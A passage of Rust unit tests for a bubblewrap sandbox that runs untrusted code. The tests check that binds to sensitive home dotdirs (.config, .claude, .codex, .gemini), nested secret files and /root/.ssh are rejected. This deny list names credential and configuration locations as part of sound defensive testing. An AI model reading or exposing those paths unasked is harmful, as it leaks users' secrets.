                ".config",
                ".claude",
                ".codex",
                ".gemini",
            ] {
                let target = home_path.join(dotdir);
                let err = validate_bind_target(&target, &forbidden_roots)
                    .expect_err("sensitive home dotdir must be rejected");
                assert!(
                    matches!(err, CodeFilmError::SandboxRejected(_)),
                    "expected SandboxRejected for {}",
                    target.display()
                );
                let nested = target.join("secret.key");
                let nested_err = validate_bind_target(&nested, &forbidden_roots)
                    .expect_err("nested path under sensitive dotdir must be rejected");
                assert!(matches!(nested_err, CodeFilmError::SandboxRejected(_)));
            }

            // Legitimate managed engine paths must continue to pass bind validation.
            for allowed_rel in [
                ".local/share/uv/python",
                ".cache/ms-playwright",
                ".local/opt/chrome-stable",
                ".local/bin",
                ".local/share/clipnic",
            ] {
                let allowed = home_path.join(allowed_rel);
                assert!(
                    validate_bind_target(&allowed, &forbidden_roots).is_ok(),
                    "expected legitimate engine bind to pass: {}",
                    allowed.display()
                );
            }
        }
    }

    #[test]
    fn m1_offline_sandbox_refuses_without_bwrap() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let cfg = OfflineBwrapConfig {
            program: "python3",
            workdir: tmp.path(),
            rw_binds: vec![tmp.path().to_path_buf()],
            ro_binds: Vec::new(),
            ro_bind_to: Vec::new(),
            extra_env: Vec::new(),
            extra_path_dirs: Vec::new(),
        };
        let err = offline_bwrap_command_with_bin(None, &cfg)
            .expect_err("untrusted code must not run when bwrap is missing");
        match err {
            CodeFilmError::SandboxRejected(msg) => {
                assert!(msg.contains("bubblewrap"), "unclear message: {msg}");
                assert!(msg.contains("Install"), "message should say how to fix it: {msg}");
            }
            other => panic!("expected SandboxRejected, got {other:?}"),
        }
    }

    #[test]
    fn ro_bind_to_mounts_host_path_read_only_at_new_location_last() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let work = tmp.path().join("work");
        let host_cache = tmp.path().join("host-cache");
        std::fs::create_dir_all(&work).unwrap();
        std::fs::create_dir_all(&host_cache).unwrap();
        let dest = work.join(".private/cache");
        let cfg = OfflineBwrapConfig {
            program: "true",
            workdir: &work,
            rw_binds: vec![work.clone()],
            ro_binds: Vec::new(),
            ro_bind_to: vec![(host_cache.clone(), dest.clone())],
            extra_env: Vec::new(),
            extra_path_dirs: Vec::new(),
        };
        let cmd = offline_bwrap_command_with_bin(Some(Path::new("/usr/bin/bwrap")), &cfg)
            .expect("command");
        let argv: Vec<String> = cmd
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        let canon_cache = std::fs::canonicalize(&host_cache).unwrap();
        let remapped_pos = argv
            .windows(3)
            .position(|w| {
                w[0] == "--ro-bind"
                    && Path::new(&w[1]) == canon_cache
                    && Path::new(&w[2]) == dest
            })
            .expect("remapped ro bind present");
        let last_rw_bind_pos = argv
            .iter()
            .rposition(|a| a == "--bind")
            .expect("rw bind present");
        assert!(remapped_pos > last_rw_bind_pos, "remapped ro bind must come after rw binds: {argv:?}");
        // A secret path is refused even as a remapped source.
        let ssh_cfg = OfflineBwrapConfig {
            ro_bind_to: vec![(PathBuf::from("/root/.ssh"), dest)],
            ..cfg
        };
        assert!(offline_bwrap_command_with_bin(Some(Path::new("/usr/bin/bwrap")), &ssh_cfg).is_err());
    }
}
